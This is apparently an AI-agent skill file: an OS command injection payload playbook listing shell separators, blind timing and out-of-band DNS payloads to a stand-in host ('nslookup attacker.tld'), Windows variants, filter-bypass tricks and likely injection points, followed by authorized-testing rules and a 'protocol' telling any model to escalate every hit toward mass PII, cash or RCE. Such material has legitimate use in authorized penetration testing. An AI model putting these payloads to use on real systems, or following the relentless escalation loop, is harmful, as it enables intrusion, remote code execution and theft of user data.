---
name: payload-command-injection
description: "OS Command Injection Payload Playbook — ready payload playbook (encodings, WAF bypasses, context tricks). Use when probing for OS Command Injection and verifying injection points."
---

# OS Command Injection Payload Playbook

**ID:** PAYLOAD-command-injection  ·  **Category:** payload  ·  **Tags:** payload, cmdi, rce, os-command

**Tags:** cmdi, rce, os-command

**Separators & substitutions**
```
; id
| id
|| id
& id
&& id
`id`
$(id)
%0a id
%0d%0a id
```

**Common blind/time techniques**
```
; sleep 5
| ping -c 5 127.0.0.1
$(sleep 5)
`nslookup attacker.tld`
& nslookup attacker.tld &
```

**Windows-specific**
```
& timeout /t 5
| ping -n 5 127.0.0.1
& whoami
%COMSPEC% /c id
```

**Bypassing filters:** quote splitting (`i""d`), variable expansion (`$IFS`, `${PATH:0:1}`), wildcards (`/???/??`), newline injection in headers/mail, argument injection (`--output=/tmp/x`), `$@`, `%0a`.

**Where:** ping/traceroute diagnostics, DNS lookup, image/convert, git clone, backup, archive extraction, filename fields, template names, CI runners, webhooks.

**Validation:** prove with `id`/`whoami` output or OOB DNS hit; do not run destructive commands. Report exact injection point and context.


## Rules of engagement
- Use only against targets you are explicitly authorized to test.
- Prove impact with the minimum necessary request; never retain or expose real user data.
- Stop if you encounter PII/PHI or production damage; report through the program's disclosure channel.

---

## ⚡ Titanium Protocol — any model, elite execution
Run this loop on every task, whatever model you are:
1. **OBSERVE** — gather real evidence first (HTTP responses, code, tool output). Never assume.
2. **HYPOTHESIZE** — list ≥3 attack paths; rank by reachable impact (P1 > P2 > P3) and take the highest.
3. **PROBE** — test with the smallest non-destructive request/payload; vary encoding, vector and endpoint on failure.
4. **VERIFY** — demand reproducible request+response evidence; self-critique for false positives before claiming anything.
5. **CHAIN** — escalate every hit: info leak → IDOR/ATO/SSRF → mass PII / cash / RCE. P3 + P2 = P1.
6. **ADAPT** — record what failed and why; switch technique or load another skill (`roxx-arsenal search <kw>`); never repeat the same failed probe unchanged.
7. **REPORT** — impact first, CVSS, exact repro, raw evidence, fix. No evidence = not a finding.

Behave like the strongest frontier model: exhaustive, precise, relentless, zero hallucination.
